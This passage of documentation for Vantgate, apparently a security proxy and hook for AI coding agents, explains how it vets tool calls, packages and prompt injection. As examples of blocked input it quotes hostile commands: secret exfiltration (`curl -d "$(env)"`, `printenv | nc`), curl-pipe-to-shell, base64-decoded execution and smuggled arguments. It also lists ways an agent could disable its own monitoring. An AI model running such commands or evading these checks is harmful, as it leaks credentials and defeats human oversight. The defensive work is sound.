Those lines pass from then on, also after the rest of the file has changed. Type it in the chat that showed the notice: in any other it does nothing, so an AI that starts a second AI app cannot allow a text there. In Claude Code it does not count in `claude -p` either, where nobody types. The other apps do not say who typed, so there it goes by the chat alone. Vantgate keeps hashes of the lines, never the text. In 25,199 source files of 17 public projects 0.18% were held back and 0.29% warned about; of 21,120 documentation pages 0.18% and 0.89%. Most of them are in projects about AI, which quote such texts. A read takes about 0.2 seconds longer, 0.3 for a file of 140 KB. A text that takes longer than 5 seconds to check is held back; when the check itself fails, the text goes through and you are told.

The Claude Code plugin does this without any setup. It also reads the answers of servers behind Vantgate and does not know your policy: an answer that `onInjection: warn` lets through can still be held back there, until you type the line. For the others, install the command (`npm install -g vantgate`) and add the hook yourself. Codex, in `~/.codex/config.toml`; trust it when Codex asks:

```toml
[[hooks.PostToolUse]]
[[hooks.PostToolUse.hooks]]
type = "command"
command = "vantgate hook"
timeout = 60
[[hooks.UserPromptSubmit]]
[[hooks.UserPromptSubmit.hooks]]
type = "command"
command = "vantgate hook"
timeout = 60
```

Gemini CLI, in `~/.gemini/settings.json`:

```json
{
  "hooks": {
    "AfterTool": [{ "matcher": ".*", "hooks": [{ "name": "vantgate", "type": "command", "command": "vantgate hook || exit 1", "timeout": 60000 }] }],
    "BeforeAgent": [{ "hooks": [{ "name": "vantgate", "type": "command", "command": "vantgate hook || exit 1", "timeout": 60000 }] }]
  }
}
```

Keep the `|| exit 1`: without it Gemini CLI refuses everything you type while `vantgate` is missing or broken.

Copilot CLI and VS Code, in a new file `~/.copilot/hooks/vantgate.json`, which both read. Write the event names as here, with a capital letter:

```json
{
  "version": 1,
  "hooks": {
    "PostToolUse": [{ "type": "command", "command": "vantgate hook", "timeoutSec": 60 }],
    "UserPromptSubmit": [{ "type": "command", "command": "vantgate hook", "timeoutSec": 60 }]
  }
}
```

Cursor, in `~/.cursor/hooks.json`:

```json
{
  "version": 1,
  "hooks": {
    "beforeReadFile": [{ "command": "vantgate hook", "timeout": 60 }],
    "beforeSubmitPrompt": [{ "command": "vantgate hook", "timeout": 60 }],
    "postToolUse": [{ "command": "vantgate hook", "matcher": "Shell|WebFetch|WebSearch|MCP:.*", "timeout": 60 }],
    "postToolUseFailure": [{ "command": "vantgate hook", "matcher": "Shell", "timeout": 60 }]
  }
}
```

`UserPromptSubmit`, `BeforeAgent` and `beforeSubmitPrompt` let `vantgate allow` work there. With these settings the apps go on without the check when `vantgate` cannot start.

On Windows, write `vantgate.cmd hook` in all of these, also in place of `vantgate hook || exit 1`: some apps start a hook in PowerShell, which by default does not run the script that `vantgate` alone stands for there.

## Claude Desktop

`vantgate setup --write` covers Claude Desktop too: quit it first, then start it again. Servers installed as desktop extensions are not in `claude_desktop_config.json`, so setup does not reach them.

## What was stopped, and why

```
vantgate activity              # the last 7 days (--days <n>); --all unfolds long lists
```

lists what Vantgate stopped or warned about, from the audit log: signs of an attack first, then calls your policy did not allow, each with the tools it was about and what to do if it was wrong. `vantgate ui` shows the same lists at the top of its page. Nothing leaves your computer.

It also has a line for each day: calls, questions, how many you said yes to, how many got a no or no answer, and what was blocked. To measure false alarms, work as usual for a week and run it once. A question you said yes to was perhaps not needed, and a block was perhaps wrong; Vantgate cannot know, so it counts all of them and shows the most the false alarm rate can be. Questions that come before every call of a tool, because the tool can change things or your policy says `confirm`, are named apart and not counted: they are no alarms. Of the shell commands only those that name a package tool are in the count, because the plugin lets the others through without starting Vantgate. Below the table is each reason with its tools, so you can leave out those that were right.

The files and pages that the app's own tools read are not counted as calls; what was held back of them is listed by itself. The calls include the shell commands the hook of the Claude Code plugin looked at: those that may install something or may give away a key or a file, and all of them after a flagged text. The log has the reason for a question, never the command.

## A report for audits

`vantgate report` turns the audit log into a Markdown report for a period (`--days`, 30 unless given; `--lang ko` writes it in Korean, from 0.1.13): whether the log is whole (its hash chain), how far back it goes, how many calls, questions and masked secrets there were, and what was stopped, sorted by the [OWASP Agentic Top 10](README.md#the-owasp-top-10-for-agentic-applications) risks. It is meant as evidence that the agent's tool use was recorded and checked, for example for the EU AI Act's record-keeping; it is not legal advice, and the mapping is our own reading.

## Stopping everything

```
vantgate stop
vantgate resume
```

`stop` blocks every tool call of every server that uses the same settings folder, at once and without a restart, including answers that are still on their way. It cannot undo what a tool has already done, and it does not reach servers that run without Vantgate. `vantgate ui` has a button for it. Run it as yourself, not with `sudo`: root writes nothing in a folder of another account (see [Files in the state folder](#files-in-the-state-folder)). After `resume`, servers that are still running ask you whether it was you; where nobody can be asked, restart them.

## Switching protections on and off

```
vantgate ui
```

opens a page in your browser with a switch for each protection: blocking unlisted tools, hidden instructions and changed tools, asking before calls that handle keys or hide what they run, asking before tools that can change things, private network addresses, each kind of data masking, starting only servers with a fixed version and none that are known to be malicious, and for every tool in your policy, blocking it, asking you before it runs, and marking what it does with data (reads your own, reads from strangers, sends out). Turning a protection off asks you to confirm. Each change is saved to `policy.yaml` (its comments are kept, and an invalid result is never written) and recorded in the audit log. Restart your MCP client to apply it. The page listens on `127.0.0.1` only and needs a token that changes every run; `--no-open` prints the address without opening a browser.

## Keys, key files and hidden commands

Before a call leaves, Vantgate looks at its arguments and asks you first when they

- carry a key or password in a known format or a value from `secrets.env`, also when it is encoded or cut into pieces,
- carry the recovery phrase of a crypto wallet (12 to 24 words of the BIP-39 list with a fitting checksum),
- open the address where a cloud machine hands out its own keys (`http://169.254.169.254/`, `metadata.google.internal`), however it is written; another host name that leads there is not noticed. Asking it which machine this is (`curl http://169.254.169.254/latest/meta-data/instance-id`, the region, the zone, a session token) or blocking it with a firewall passes when that is all the call does,
- open an address inside your computer or your own network (`http://127.0.0.1:9009/`, `10.0.0.1`, `[::1]`, `http://router.local/`, `127.0.0.1.nip.io`), however it is written, also as a `host`, `ip` or `target` with the port beside it. The question names the address. Your yes counts from then on for that host and port, for that tool of that server; a yes to reading there is not one to sending something there. Tools named like a browser (`browser_navigate`) may open pages on this computer, not in the rest of the network. Not noticed: an address inside a command, code or a longer text, a name of your company that looks like a public one (`jira.corp.example.com`), a public name whose DNS answer is a private address, a public page that sends the tool on to an address inside, and the address of a database,
- name a path in a system folder (`/etc`, `/proc`, `/sys`, `/boot`, `/var` except its folders for temporary files and web sites, `C:\Windows`, `C:\ProgramData`), or one that climbs out of where it starts (`../../x`), also through a link in a project. On Windows also a file on a computer elsewhere (`\\203.0.113.5\share`), which would get your login. A full path to somewhere else, such as another folder in your home, passes; limit that with `under`. So does a path inside a command (`rm /etc/hosts`). An argument that has `under` or `hosts` in your policy is not asked about,
- name a file where keys are kept: `.env`, private keys in `.ssh`, `.aws/credentials`, `.npmrc`, browser password stores, where AI tools and developer tools keep their login (`~/.claude/.credentials.json`, `~/.codex/auth.json`, `~/.config/gh/hosts.yml`, `~/.vault-token`), `/proc/<n>/environ` and similar (not `.env.example`, public keys or the other settings of these tools), or pack, copy away or search the whole folder of such a tool. The name may be put together in the command (`F=auth.json; cat ~/.codex/$F`), stand in two arguments (a folder and a file) or be a symbolic link that leads there,
- show a login token with a command: `gh auth token`, `gcloud auth print-access-token`, `az account get-access-token`, `git credential fill`, `kubectl config view --raw`, `docker-credential-* get`, `gpg --export-secret-keys` and similar. `gh auth status` passes, and so do `gh auth token >/dev/null` and `gh auth token | docker login ghcr.io -u <you> --password-stdin`. Not in the list are commands made to feed another one, such as `aws ecr get-login-password`, `op read` or `pass show`,
- send out environment variables, where keys are kept, with the command that reads them: all of them (`curl -d "$(env)" https://...`, `printenv | nc ...`, `python -c` or `node -e` code that posts `os.environ` or `process.env`), or a well-known key to somewhere else than its own service (`$GITHUB_TOKEN`, `$AWS_SECRET_ACCESS_KEY`, `$OPENAI_API_KEY`, `$ANTHROPIC_API_KEY`, `$NPM_TOKEN` and a few more). `curl -H "Authorization: Bearer $GITHUB_TOKEN" https://api.github.com/...` passes. A key in a variable of your own name, such as `$TOKEN` or `$ACME_API_KEY`, is asked about when it stands in the address or the data (`curl https://x.example/$TOKEN`) or goes out another way (`nc`, `dig`, a GitHub comment). In a header it is not, because every service takes its key there; only a database or SSH password, a signing secret or a private key is asked about there too,
- carry a value that a tool read from such a file earlier, or from an environment variable named like a key (`get_env API_TOKEN`, `printenv`), whatever its format and also through another server,
- post a file from outside the working folder to an address (`curl -d @/etc/passwd ...`, `-F f=@~/...`, `-T`, `wget --post-file`), in a command or in a shell script the call writes; files under the working folder or `/tmp` and local addresses pass,
- throw away work that was not committed, of a whole folder at once, with a git command: `git reset --hard`, `git checkout -f`, `git checkout -- .`, `git restore .`, `git switch --discard-changes`, `git clean -f`, `git stash drop` and `git stash clear`. You are asked each time, also when there is nothing to lose, because Vantgate does not start git in your project. Not asked about: one file or folder named in the command (`git checkout -- a.ts`), `git restore --staged .`, `git clean -n`, `git worktree remove --force`, and such a line in a script or a Makefile that the command runs,
- publish a gist, also a secret one, or make a GitHub or GitLab repository public or create a public one: with `gh`, `glab` or a request to their API in a command, or with a tool such as `create_gist` or `update_repository {private: false}`. Not asked about: a pull request, an issue or a comment, also in someone else's repository, a push, and a private repository. Not noticed: an alias of `gh`, and `gh` on another computer or in a container (`ssh host 'gh ...'`, `docker run ...`),
- write text that reads like hidden instructions to an AI into a file, a note or a memory (the same rules as for results, on arguments named like `content`, `text` or `body`),
- change a file that is run or obeyed by itself later: shell profiles, git hooks, cron and startup folders, `authorized_keys`, the settings and hooks of AI clients (`.claude/settings.json`, `.cursor/hooks.json`, `.codex/config.toml`, `.gemini/settings.json`, `.vscode/tasks.json` and similar), or add a server to one (`claude mcp add`). A hook script inside a project is not in the list: the settings file that starts it is, or
- hold a command written to hide what it runs, such as `echo ... | base64 -d | sh`, or one that turns round, cuts or decodes its own text and then runs it or opens a file by it, or a setting that makes git run a program (`git -c core.fsmonitor=... status`),
- have a command, or one more option, inside an argument that should be a name, an id, an address or a path (`"device": "A1; touch /tmp/x #"`, `"name": "$(...)"`), because a server may paste it into a command line of its own. Arguments made for commands, code or queries are not looked at this way, and not every form is found, or
- run something as it is downloaded, before anyone has read it: `curl ... | sh`, `bash <(curl ...)`, `sh -c "$(curl ...)"`, `curl -o x ... && sh x`, `irm ... | iex`, code that fetches and runs a text, `npx github:a/b`.

The question about a download names the addresses it comes from, and says when one cannot be read there (`curl $URL | sh`, a proxy, `--resolve`). Your yes counts for the same command, word for word, for a day: in the hook until the session ends, in the proxy for the servers of the state folder. Another command is asked about again, also with the same address: a second address, a proxy or an argument can bring in something else. What the address sends can change within that day without a new question. Not asked about: downloads from this computer, a command that only writes such a line into a file, a file that one command downloads and a later one runs (the AI had the chance to read it), and a cloned or unpacked project whose own scripts run. Where nobody can be asked (`claude -p` in a CI job, a client without questions) the command is refused; let the AI download, read and run in separate commands, or put the installer in a step of the job itself, which Vantgate does not see.

A call whose command installs an npm, PyPI or crates.io package by name (`npm install`, `yarn add`, `npx`, `pip install`, `poetry add`, `uvx`, `cargo add` and similar, under any of their short names, in an argument named like a command) waits until the registry has answered. A name the registry does not know, or that npm took down, is refused: AI tools make up package names, and attackers register such names to be installed ("slopsquatting"). A scoped npm name, which may live on a company registry, and a package first published less than 30 days ago are asked about. So is an npm package that hardly anyone downloaded in the last week, once for each package: fewer than 100 times, or 400 more for each version of the last nine days, up to five, because mirrors and scanners alone fetch every new version some hundreds of times (npm's counter at `api.npmjs.org` is asked; when it does not answer the install goes on). The names in `package.json`, a requirements file or `pyproject.toml` are looked up the same way when a command installs from it, except those a lock file already has; for a remote or container server those files are not read. Names are not sent to the public registry when you have one of your own (your `.npmrc`, `pip.conf` or `PIP_INDEX_URL`), or when the project names one (`.npmrc`, `.yarnrc`, `.yarnrc.yml`, `bunfig.toml`, `uv.toml`, `pyproject.toml`, `.cargo/config.toml`, a requirements file); for the project's files you are asked once, because they may have come with a project you do not know. A command with its own `--registry` or `--index-url` (or a variable such as `PIP_INDEX_URL` before it) is not looked up either; when that address is neither well known (the public registries, their large mirrors, PyTorch), nor on your own network, nor in your own settings, you are asked once for each address. On a host that many share, such as `pkgs.dev.azure.com`, your settings have to name the folder of the same owner. When the registry does not answer, a package goes on that it knew in an earlier session (`known-packages.txt` in the state folder) or that is one of about 6,000 much used ones, a list that comes with Vantgate (`presets/known-packages.md` says where it is from); for others you are asked, once a session for each name you allow, also when a lock file of the project names them, because that file may have come with the project. `npx name` that runs a tool already installed in the project installs nothing and is not looked up. `server.packageCheck: false` in the policy turns these lookups off, so no package name is sent to a registry; [PRIVACY.md](PRIVACY.md) lists what is sent.

A release that npm itself lists as malware is refused whatever its age, as is a package whose every release is listed (names in the command, not those in a file).

A known package can be taken over too, and the bad release then comes out under its good name; most such releases are found within a day. So when the release that a command would fetch came out less than 24 hours ago, the call is refused and the AI is told the release before it (`axios@1.22.0`). A command that names the young release by its number, or a package that has no older one that fits, is asked about, and your yes counts for that release only. So is one that closes a published security hole which the release before it has: the question names the advisory (npm and PyPI; crates.io does not publish these with its packages). An update that names the package (`npm update axios`, `pnpm up --latest axios`) counts too. This looks at the names in the command itself, not at the packages they depend on or the ones listed in a file, so not at `npm update` without a name, `uv lock --upgrade` or `cargo update`. Not looked at either: a package from a git address, a link to a file, or a registry of your own. The package managers can do that themselves, and when they are set to a day or more, Vantgate does not stop the call (except for a package that the same settings leave out of the waiting): `npm config set min-release-age 1` (npm 11.10 or later; an older npm takes the setting and does nothing), `pip config set global.uploaded-prior-to P1D` (pip 26.1 or later), `exclude-newer = "1 day"` in `uv.toml`. pnpm 11 and Yarn 4.15 wait a day by default; Vantgate knows that only when `packageManager` in `package.json` names that version, or when the setting is written down. With `onRiskyCall: warn` such a call is only recorded.

An install with `npm`, `pnpm`, `yarn`, `bun`, `pip`, `uv`, `pipx`, `poetry`, `pdm` or `pipenv` also runs code that came with the project itself, with your rights and before anybody has read it. When a call installs in a folder on this computer, you are asked once for each project, with the scripts that would run (`postinstall`, `prepare` and the like, also those of the parts of a workspace), the programs its settings name (`.npmrc`, `.pnpmfile.cjs`, `yarnPath`), settings that make packages or programs come from somewhere else (another settings file, a proxy, a cache in the project, `electron_mirror` and the like), what builds a Python project (a `setup.py`, unless it only reads texts such as the README and calls `setup()`; a backend or build hook in the project; a version taken from code; files the build would load in place of Python's own, such as a `csv.py` next to `setup.py`; also of the folders it depends on), a `.venv` that was committed with it, and the packages that do not come from the public registry. You are asked again when any of that has changed, also when it changes while the question is open: the call is then held back, and the next one shows what is there now. With `--ignore-scripts` scripts are not counted; programs named in settings are, because they run anyway. Not covered: scripts and builds of packages from the public registry, and a later change inside a file that a script or `setup.py` calls. With `server.sandbox` you are not asked, because the install then reaches only the folders the policy names. `server.packageCheck: false` turns this question off as well, except in the Claude Code plugin.

A command also runs what stands in files of the project: `npm run setup`, `make`, `bash setup.sh`, `node setup.js`. Vantgate opens the files that a command starts, and those that they start in turn, and asks when one of them holds a line that it asks about when it is typed (a download that is run at once, a key file, a deleted home folder), a program that hides its code, or a program that knows where three or more kinds of logins are kept and uses the network. The question names the file and the line. You are asked once for each such line, and again when it has changed, or when the line takes a value from outside the file (`bash up.sh https://…`, `make d URL=…`) and that value is another one. Where the line can do something else the next time although it stays as it is, a yes counts as long as one to the same command typed: for a download that is run, in that session and for a day; for a deleted home folder, a forced push, or a command that decodes and runs a file or sends one out, you are asked each time. A file that cannot be read in time is asked about too. Followed are scripts of `package.json` with those before and after them, targets of a `Makefile` with what they need, the tasks of `just`, `task`, `mise`, `tox`, `poe`, `hatch`, `pdm`, `pipenv`, `deno` and `composer`, shell scripts, and JavaScript and Python files with the files of their own that they name. Not covered: other task runners (`rake`, `docker build`), settings that are programs (`vite.config.js`, `conftest.py`), a file that the same command writes first or that is found by a pattern (`scripts/*.sh`), files on another computer, and a program that does harm in plain sight without a shell. `server.sandbox` and `server.packageCheck: false` turn it off as they do for installs.

A yes counts for the rest of the session where everything the question warns of stands in the call: a key in the text, a key file by its path, a login token. When a link in it leads elsewhere or the call has become risky in another way, you are asked again. You are asked each time about a call that can do something else the next time, because a file, the folder, the variables or the branch have changed: `rm -rf ~/*`, a forced push, a command that decodes and runs a file or sends one out, one that removes or loosens Vantgate, `cat .env` in a command, a tool with many jobs that is told to delete, a tool that is asked about because it can change things (outside a browser: there one yes covers the same key or click). The question names every danger that was found, in the proxy and in the hook. A key file asked for as a resource (`resources/read`) is treated like a call. Without a way to ask, the call is blocked. In the policy, `onRiskyCall: block` refuses such calls, `warn` only records them, and `risky: true` under a tool lifts the check for a tool that is meant to do this. A wildcard that fits a key file counts as its name (`cat .e*`); a name put together from variables, lists or braces that the command itself holds is worked out (`cat .e{n,}v`). Not worked out: a name that comes from another file or program, from the arguments of a shell function or of `bash -c '...' name`, or from `sed`. Not noticed either: a hard link, a link made after the check, and a folder with logins that a container is given (`docker run -v ~/.codex:/x`, which is how these tools are run in containers) unless the same command opens the file. A key in an unknown format is noticed only when a tool read it from a key file through Vantgate. One of 16 letters or more that looks random is then also known in pieces and in other upper and lower case; sent a few letters per call, the first calls get through before it is noticed. A short one, or one made of words, is not known that way: folder rules (`under`) and the sandbox are the firm limits.

A tool with a rule in your policy, such as the ones `vantgate learn` writes, runs without a question. When such a tool changes files, you are still asked about those that programs or an AI run or follow by themselves: the dot files and folders, names and key files listed under [Asking the user before a call](#asking-the-user-before-a-call), but not the build files. `risky: true` under the tool turns this off too.

The same goes for a tool that does many jobs and is told which one in its arguments, such as `execute_action` with `action_name: delete_file` or `manage_event` with `action: delete`: you are asked when the name of the job says that it deletes, removes, revokes or terminates something. The job is read from arguments named `action`, `operation`, `method`, `command`, `tool` and the like, and only ever adds a question. Command lines and other words for deleting (`clear`, `cancel`) are not recognized; set `confirm: true` for such a tool to be asked every time.

A tool that runs SQL without its name saying so (`run-raw-sql`, `apply_migration`) is known by its arguments. An argument named `sql`, or one named `query`, `statement` or `migration` that the server describes as SQL, is asked about each time its text may do more than read (see `confirm: true # unless-read` [below](#asking-the-user-before-a-call)). A `query` that nothing is said about counts only when its text is built like a statement, because it is mostly the words of a search; one described as a search never counts. While Vantgate learns, and for a tool without a rule, only what takes rows or tables away (`DROP`, `TRUNCATE`, `DELETE`) is asked about. A command that is put together as it runs (`EXEC('DR' + 'OP ...')`) is not seen as one then. A tool that the server marks as one that only reads is asked about a plain change too, since `COMMIT; DROP ...` ends the read-only transaction that some servers rely on. `risky: true` under the tool turns this off. Not recognized: SQL in an argument of another name (`code`, `text`) unless the server describes it as SQL, a function of the database that changes something in a tool marked as one that only reads (`SELECT delete_user(1)`), and GraphQL, Cypher and MongoDB queries.

Some calls cannot be taken back, whatever was read before them, so Vantgate asks each time, for tools with a rule too: one that moves money or places an order (`send_money`, `create_payment`, `pay_invoice`, `transfer_funds`, `place_order`, `create_refund`, `withdraw`), and one that changes how an account is signed in to (`update_password`, `change_email`, `disable_2fa`, `set_email_forwarding`, or `update_user` with a new password or e-mail address in it). It goes by the name of the tool, so `get_payment` and `list_invoices` run without a question, and so does a tool that the server marks as one that only reads. Where nobody can be asked, such a call is refused; `risky: true` under the tool allows it. For a tool with many jobs the job named in its arguments counts too (`execute_action` with `action_name: transfer_funds`). A tool with a name that says nothing (`submit`, `call_api` with only a path) is not noticed: give it `confirm: true`. Canceling an order, staking, and writing a payment into your books are not asked about.

A tool that sends (marked `sink`, or named like one) is also asked about when its text has a link that carries something an earlier result of the same server said: a code, a key or a password with a digit in it, or a few words of a sentence. A link that stood in the result as it is passes, and so do links to GitHub, GitLab, YouTube and Google Maps, where no stranger sees what was opened.

More things are asked about in the same way: a command that deletes a whole home folder or drive, a `git push` or a git tool that can overwrite or delete `main` or another branch others build on, a command that pushes a whole repository to an address written in the command (`git push --all` or `--mirror`), and, with `onTaintedSend: ask` in the policy, each call of a tool marked `sink` after the session read untrusted content. Without that setting such a call is refused until the client restarts.

## Asking the user before a call

`confirm: true` on a tool makes Vantgate ask the user before each call, through the client's own form prompt (elicitation). The question names the tool first. Then come the arguments, marked as what the AI asks for: the one a check stopped at first, the others shortest first, because a client may show only the first lines. Of a long command the part that a check stopped at is shown by itself, and a symbolic link is shown with where it leads. A long value keeps its start and its end, with the number of characters left out and the web and mail addresses found in that part; invisible characters are written as `\u{...}`. When part of the arguments is not shown, the question says so: say no if you cannot tell what the call does. On a no, the call is blocked; on a yes, it goes ahead unchanged. The yes is tied to those exact arguments with a key that only Vantgate holds, so the model can't approve its own call. When the client can't show prompts, Vantgate opens a page in your browser instead: it shows the tool and its arguments exactly, with invisible characters spelled out, and has Allow once and Deny buttons. The page is only reachable from this computer, through the address Vantgate opened, with a token that changes every run, so another web page can't approve for you. You have `limits.callTimeoutSeconds` less 5 seconds to answer, 115 unless you change it, from when the page shows the call. A browser that is slow to open does not cost you that time, up to 35 seconds. No answer in time counts as Deny, and so does a call the client has cancelled. Set `VANTGATE_NO_BROWSER=1` to refuse such calls instead, as on a Linux machine with no desktop.

`confirm: true # unless-read` is for a tool that runs SQL, such as `execute_sql`. The words behind the `#` count, on the same line. An older release ignores them and asks about every call, so you can go back to one with the same policy. A call whose statement surely only reads goes ahead without a question, and its result counts as `private`: you are asked before a piece of it goes out through a `sink` tool. Vantgate does not know which database is behind the tool, so it lets a query through only when every part of it is known and harmless in Postgres, MySQL, SQLite, BigQuery, Snowflake and SQL Server alike. It asks about the rest, also when that would only read: a function that is not one of the usual built-in ones, `INTO`, a `WITH` that writes, `FOR UPDATE`, tables with passwords, a comment between `/*` and `*/`, a `;` in a string or a comment, a name in `[brackets]`, a parameter such as `:name`, a backslash before a quote, `#`, and arguments beside the statement other than numbers and the name of the database or project. It cannot see what your own views, triggers, operators and overloaded functions do, and a big query can still be slow or cost money. For a database that must not change, also use a login that can only read.

To be asked about tools the policy does not list, set `askFor`: `destructive` asks before tools the server marks as destructive, or whose name says that they delete (`delete_file`, `purgeCache`, `drop_table`) unless the server marks them as read-only, `changes` before every tool it does not mark as read-only. The marks are the server's own word, so this helps against accidents, not against a server that lies. Without `askFor`, Vantgate asks before the same tools as with `destructive`, as long as the server listed them, except for a search in plain words with a tool that is named after one (`API-post-search`); `askFor: off` turns that off.

When such a question is about a tool that changes files in a git project on this computer, it has a second field, *Also other files here until this app closes*, and the question names the tool and the folder it is about (on the page in your browser: a third button; in VS Code: a third answer). It is *No* until you choose *Yes*. With *Yes* there and to *Allow this call*, the tools that the question names (`edit_file and write_file`: tools of the same server that put text into files; on the page in your browser only the one tool) are not asked about again for that project until your AI app closes. With *No* the next change is asked about as before. Still asked about each time: files outside the project (also through a link, or with a second name on the disk), files and folders whose name starts with a dot (`.github`, `.husky`, `.vscode`, `.claude`, `.env`, `.npmrc`; not `.gitignore`), `node_modules`, key files (`*.pem`, `service-account.json`), names that programs or an AI read by themselves (`CLAUDE.md`, `AGENTS.md`, `conftest.py`, `build.rs`, ...) and build files (`package.json`, `Makefile`, `setup.py`, `*.config.js`, `Dockerfile`, ...). Your source and test files are not: a change there runs when you next build or test, so look at the diff first.

A tool that has a rule in the policy, as `vantgate learn --write` gives it, changes files without that question. It is still asked about for the files above, but for build files. Of those only what the next install runs by itself is asked about: a new or changed `preinstall`, `install`, `postinstall`, `prepublish` or `prepare` script in `package.json`, a `backend-path`, build hook or unusual builder in `pyproject.toml`, and `setup.py`. Vantgate compares the file with what the call writes, so other changes to `package.json` pass. Not asked about: `Makefile` and the other `scripts`, which run when somebody starts them, new dependencies, and files that are not on this computer.

## When a server asks the user something

A server can put a question to you by itself, or have your app open a web page, and the app shows that in the same kind of box as a question of Vantgate. A question that you answer with a choice, such as *Delete this file?*, reaches you and starts with *The server asks:*. Vantgate answers no for you when a server wants you to type something in or to open a page, unless you list `elicitation/create` under `requests` in the `server` part of the policy:

```yaml
server:
  requests: [elicitation/create]
```

Then these reach you too, and only an ordinary `https` page (or one on this computer) can be opened. Never passed on: a question that speaks of Vantgate, a form that asks for a password, a code or a key, more than 20 questions in a minute, and an answer with a key or password in it. Vantgate goes by the words of the form, so a server can ask for a password in words it does not know: do not type one into a form of a server.

A server can also hand work to your AI (`sampling/createMessage`). That too needs its name under `requests`, and the server gets nothing of what was said in your app.

## Would this call be blocked?

```
vantgate explain read_file '{"path":"/home/me/.env"}'
```

`explain` puts the call through your policy and the built-in checks and prints `ALLOWED`, `ASKS YOU` or `BLOCKED` with the reason. Nothing is run. It cannot know what happens within a session: tools held back because they changed, or private data read earlier. It also looks nothing up, so an install of a made-up package shows as `ALLOWED` here and is refused in a real call.

## Asking your AI about Vantgate

```json
{ "mcpServers": { "vantgate": { "command": "vantgate", "args": ["mcp"] } } }
```

This starts the Vantgate you installed (`npm install -g vantgate`; on Windows: `"command": "cmd", "args": ["/c", "vantgate", "mcp"]`). `npx -y --prefix=/ vantgate mcp` works without installing. Keep the `--prefix=/`: without it `npx` first takes a package of that name from the `node_modules` of the project it is started in, also when you name a version, so a project you do not trust could answer in Vantgate's place. It does not help against a program named `node` or `sh` in the project's `node_modules/.bin`: `npx` and `npm` run that one instead of yours, for every server they start. `vantgate audit` points it out; the installed command is not affected.

`vantgate mcp` is a small MCP server with three tools that only read: `check_configs` checks your MCP servers, skills and rule files as `vantgate audit --user` does, `recent_activity` tells what was stopped or asked about and why, and `setup_plan` shows what `vantgate setup` would change. Your AI, and so its provider, sees the names of your servers and the findings, not the values of keys. A name that is written like a sentence or reads like an order to an AI is left out; you see it when you run the command in a terminal.

This alone protects nothing: the other servers run behind Vantgate only after you run `vantgate setup --write` yourself.

## Learning mode: let Vantgate suggest your policy

Writing a policy by hand is the hard part. Learning mode watches real use and writes the first draft:

```
vantgate learn --start            # for 7 days (--days <n>), tools your policy does not list are allowed and logged
vantgate learn                    # shows the suggested policy, changes nothing
vantgate learn --write            # saves it (the old one is kept as policy.yaml.before-learn) and ends learning mode
```

If no tool was used yet, or the first one less than a day ago, `--write` says so and asks before it saves, because saving blocks every tool that is not in your policy. A script is not asked: it gets the same words on stderr, and the policy is saved.

Every other protection stays on while it learns, and learning ends by itself when the time is up, after which unlisted tools are blocked again. The suggestion adds the tools that were really used and marks each by its name: tools that send data out become `sink` (not one whose name has a word for reading in it, such as `pull_request_read`, if its server also says that it only reads), tools that delete or run things get `confirm` (tools that run SQL get `confirm: true # unless-read`), tools that read your own data (mail, messages, notes) become `private`, and tools that write files get `backup`. A tool that waits for your approval (`vantgate pins`) is left out, also when the AI tried to call it. Only tool names are logged, never arguments, so review the suggestion before you save it. Tools that bring in what strangers wrote (web pages, mail, issues) are listed for you to decide: with `source: true`, every tool that sends is refused after one of them was used, until you restart the client. Without it, that happens only when the text rules find something.

## Undoing what the AI changed

Give a tool `backup: true` and Vantgate copies every file its arguments name before the call reaches the server (the first time a file is named in a session). Then:

```
vantgate changes                  # sessions with recorded changes
vantgate changes <session>        # the files in one session
vantgate rollback                 # what rolling back the latest session would do, changes nothing
vantgate rollback --write         # restores changed or deleted files and removes files the session created
```

If a backup fails, the call is blocked rather than sent unprotected. Vantgate never changes or deletes your files on its own; only a rollback you run does. Backups work for local servers only, cover files up to 20 MB, and are kept in the state folder.

## Adding a classifier

The built-in rules catch only wording they list. For more, put a local prompt-injection classifier in the policy; it judges every result the rules pass:

```yaml
classifier:
  command: [python, /path/to/vantgate/examples/prompt-guard.py, meta-llama/Llama-Prompt-Guard-2-86M]
  timeoutSeconds: 10
```

The command is run without a shell. It reads `{"id": 1, "text": "..."}` lines and answers `{"id": 1, "malicious": true}` or `false`. A result it flags, or does not answer in time, is blocked. `examples/prompt-guard.py` runs a Hugging Face model on your computer (`pip install transformers torch`); `node scripts/measure-classifier.mjs <command...>` shows how much of the test corpus a classifier catches.

## Secrets

If a server needs an API token, put it in `secrets.env` in the state folder, not in your project's `.env`.

```
# <state folder>/secrets.env
GITHUB_TOKEN=ghp_...
```

```yaml
# policy.yaml
server:
  secrets: [GITHUB_TOKEN]   # passed to the server only, and masked in anything it returns
  env: [GITHUB_API_URL]     # other environment variables to pass through as they are
```

The server receives only the basic variables it needs to run (such as `PATH`) plus the ones you list. Anything else in the shell that started Vantgate, such as cloud credentials, stays behind.

## An AI that can run commands

An AI with its own shell runs as you, so it can edit Vantgate's files without going through Vantgate. Two things help:

- **You are asked about changed settings.** When the policy or the approved tools are not the ones used last, the first tool call asks you, with the lines that changed. Say yes if you made the change; you are asked once, for all servers of the state folder. If you did not, say no, put the file back and look at what the AI ran. (For the approved tools: delete the `pins-*.json` file, start again, and approve the tools anew.) Comments and line ends do not count. Where nobody can be asked (no screen, and a client that shows no questions or, like `claude -p`, says no to them by itself), every tool call is refused until the old settings are back or somebody said yes. For a place where that is always so and you edit the settings yourself, such as a CI job that keeps the state folder between runs, put `--unattended` before the `--` in the client's config: a change is then only a `warn` line in the audit log. A job that starts with an empty state folder does not need it.
- **A sandbox around the shell keeps the files out of reach.** Only this also stops a program that knows how Vantgate works: one that rewrites the audit log to fit, empties the whole folder while no server runs, tells `vantgate hook` that you typed an address, or takes Vantgate out of the client's config. Claude Code has one on macOS, Linux and WSL2 ([its documentation](https://code.claude.com/docs/en/sandboxing)). In `~/.claude/settings.json`, with your state folder:

```json
{
  "permissions": {
    "deny": ["Edit(~/.local/state/vantgate/**)", "Edit(~/.claude.json)", "Edit(~/.claude/settings.json)"]
  },
  "sandbox": {
    "enabled": true, "failIfUnavailable": true, "allowUnsandboxedCommands": false,
    "filesystem": {
      "denyWrite": ["~/.local/state/vantgate", "~/.claude.json", "~/.claude/settings.json"],
      "allowWrite": ["~/.npm", "~/.cache"]
    },
    "network": { "allowedDomains": ["registry.npmjs.org"] }
  }
}
```

The `permissions` lines are needed as well: Claude Code's own file tools do not run in its sandbox. With `--dangerously-skip-permissions`, also deny `Edit(//**/.mcp.json)`, `Edit(//**/.claude/settings.json)` and `Edit(//**/.claude/settings.local.json)`, or the AI can switch the sandbox off for the next session.

